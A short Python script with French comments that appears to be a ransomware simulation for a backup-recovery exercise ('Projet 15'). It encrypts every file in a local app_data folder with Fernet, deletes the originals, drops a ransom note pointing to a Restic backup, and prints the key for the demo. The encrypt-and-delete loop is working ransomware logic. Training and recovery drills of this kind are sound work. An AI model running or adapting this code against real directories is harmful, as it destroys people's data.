from datetime import datetime
from pathlib import Path
from cryptography.fernet import Fernet

APP_DATA_DIR = Path("app_data")


def encrypt_working_directory(expose_key_for_demo: bool = True) -> tuple[int, str | None]:
    """Simule une attaque par rançongiciel en chiffrant tous les fichiers du répertoire de données avec Fernet (AES)."""
    key = Fernet.generate_key()
    cipher = Fernet(key)

    encrypted_count = 0
    for fpath in list(APP_DATA_DIR.glob("*")):
        if fpath.is_file() and not fpath.name.endswith(".locked") and fpath.name != "RANSOM_NOTE.txt":
            raw_data = fpath.read_bytes()
            encrypted_data = cipher.encrypt(raw_data)
            fpath.with_name(fpath.name + ".locked").write_bytes(encrypted_data)
            fpath.unlink()
            encrypted_count += 1

    note = APP_DATA_DIR / "RANSOM_NOTE.txt"
    note.write_text(
        "=== SIMULATION RANÇONGICIEL (PROJET 15) ===\n"
        f"Date : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        f"Éléments chiffrés : {encrypted_count}\n"
        "Votre base de données universitaire a été chiffrée. Restaurez depuis votre sauvegarde isolée Restic.\n",
        encoding="utf-8",
    )

    exposed_key = key.decode("utf-8") if expose_key_for_demo else None
    return encrypted_count, exposed_key


if __name__ == "__main__":
    n, k = encrypt_working_directory()
    print(f"Simulation terminée : {n} élément(s) chiffré(s).")
    if k:
        print(f"[DÉMO UNIQUEMENT] Clé de chiffrement : {k}")
